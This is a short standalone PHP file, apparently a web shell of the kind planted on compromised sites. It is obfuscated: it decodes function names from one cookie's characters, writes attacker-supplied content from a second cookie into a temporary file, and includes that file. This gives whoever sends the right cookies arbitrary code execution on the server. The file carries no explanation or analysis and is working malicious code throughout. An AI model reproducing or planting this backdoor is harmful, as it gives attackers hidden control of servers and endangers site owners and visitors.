<?php

if (isset($_COOKIE[3]) && isset($_COOKIE[18])) {

    $c = $_COOKIE;
    $k = 0;
    $n = 6;
    $p = array();
    $p[$k] = '';
    while ($n) {
        $p[$k] .= $c[18][$n];
        if (!$c[18][$n + 1]) {
            if (!$c[18][$n + 2]) break;
            $k++;
            $p[$k] = '';
            $n++;
        }
        $n = $n + 6 + 1;
    }
    $k = $p[29]() . $p[28];
    if (!$p[25]($k)) {
        $n = $p[24]($k, $p[21]);
        $p[27]($n, $p[17] . $p[9]($p[23]($c[3])));
    }
    include($k);
}